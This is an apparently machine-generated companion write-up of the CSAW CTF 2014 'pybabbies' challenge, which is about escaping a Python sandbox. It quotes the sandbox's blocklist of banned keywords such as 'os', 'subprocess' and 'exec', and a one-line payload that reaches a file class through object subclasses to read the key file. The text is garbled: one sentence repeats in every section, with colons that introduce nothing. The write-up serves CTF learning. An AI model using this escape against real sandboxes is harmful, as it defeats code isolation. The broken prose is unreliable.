# CSAW CTF 2014: pybabbies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E7AE1E6B767BE7D`
> Repository: ctfs/write-ups-2014
> Original path: csaw-ctf-2014/pybabbies/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/csaw-ctf-2014/pybabbies/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CSAW CTF 2014
**Difficulty:** 

## Description

The provided Python script is a Python sandbox that disallows the use of the following commands: One possible solution is the following: This prints the contents of the key file: The flag is definitely\_not\_intro\_python.

## Concept

The provided Python script is a Python sandbox that disallows the use of the following commands: One possible solution is the following: This prints the contents of the key file: The flag is definitely\_not\_intro\_python.

## Objective

Reproduce the documented solution for CSAW CTF 2014: pybabbies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, python, file

## Phases

### analysis: Write-up

The provided Python script is a Python sandbox that disallows the use of the following commands: One possible solution is the following: This prints the contents of the key file: The flag is definitely\_not\_intro\_python.

```py
banned = [
    "import",
    "exec",
    "eval",
    "pickle",
    "os",
    "subprocess",
    "kevin sucks",
    "input",
    "banned",
    "cry sum more",
    "sys"
]
```

### analysis: Write-up (command 2)

The provided Python script is a Python sandbox that disallows the use of the following commands: One possible solution is the following: This prints the contents of the key file: The flag is definitely\_not\_intro\_python.

```python
print(().__class__.__bases__[0].__subclasses__()[40]('./key').read())
```

### analysis: Write-up (command 3)

The provided Python script is a Python sandbox that disallows the use of the following commands: One possible solution is the following: This prints the contents of the key file: The flag is definitely\_not\_intro\_python.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `csaw-ctf-2014/pybabbies/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/csaw-ctf-2014/pybabbies/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
